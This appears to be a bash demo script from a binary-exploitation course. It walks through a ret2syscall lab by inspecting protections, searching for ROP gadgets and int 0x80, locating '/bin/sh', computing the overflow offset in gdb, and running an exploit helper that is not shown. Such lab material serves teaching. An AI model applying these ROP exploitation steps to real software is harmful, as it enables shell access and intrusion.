#!/usr/bin/env bash
source "$(dirname "${BASH_SOURCE[0]}")/common.sh"

DIR="$CH/basic/ret2syscall"
cd "$DIR"
BIN="./ret2syscall"

_title "3. ret2syscall：gadget + int 0x80 执行 execve"

_cmd "checksec --file=$BIN"
checksec --file="$BIN" 2>&1
_cmd "cat rop.c"
cat rop.c
_pause

_cmd "搜索 pop 寄存器 gadget"
ROPgadget --binary "$BIN" --only 'pop|ret' 2>/dev/null | grep -E 'pop eax ; ret$|pop edx ; pop ecx ; pop ebx ; ret$'
_cmd "搜索 int 0x80"
ROPgadget --binary "$BIN" 2>/dev/null | grep ' : int 0x80$'
_pause

_cmd "查找 /bin/sh 地址"
python - <<'PY'
from pwn import *

elf = ELF('./ret2syscall', checksec=False)
print("/bin/sh =", hex(next(elf.search(b'/bin/sh'))))
PY
_pause

_cmd "gdb：在 gets 处下断点，计算偏移"
/usr/bin/gdb -nx -q -batch "$BIN" \
  -ex 'set pagination off' \
  -ex 'b gets' \
  -ex 'run' \
  -ex 'p/x $ebp' \
  -ex 'p/x *(unsigned int*)($esp+4)' \
  -ex 'p/x $ebp - *(unsigned int*)($esp+4)' 2>&1
_pause

_run_exp "$DIR" 1
_pause
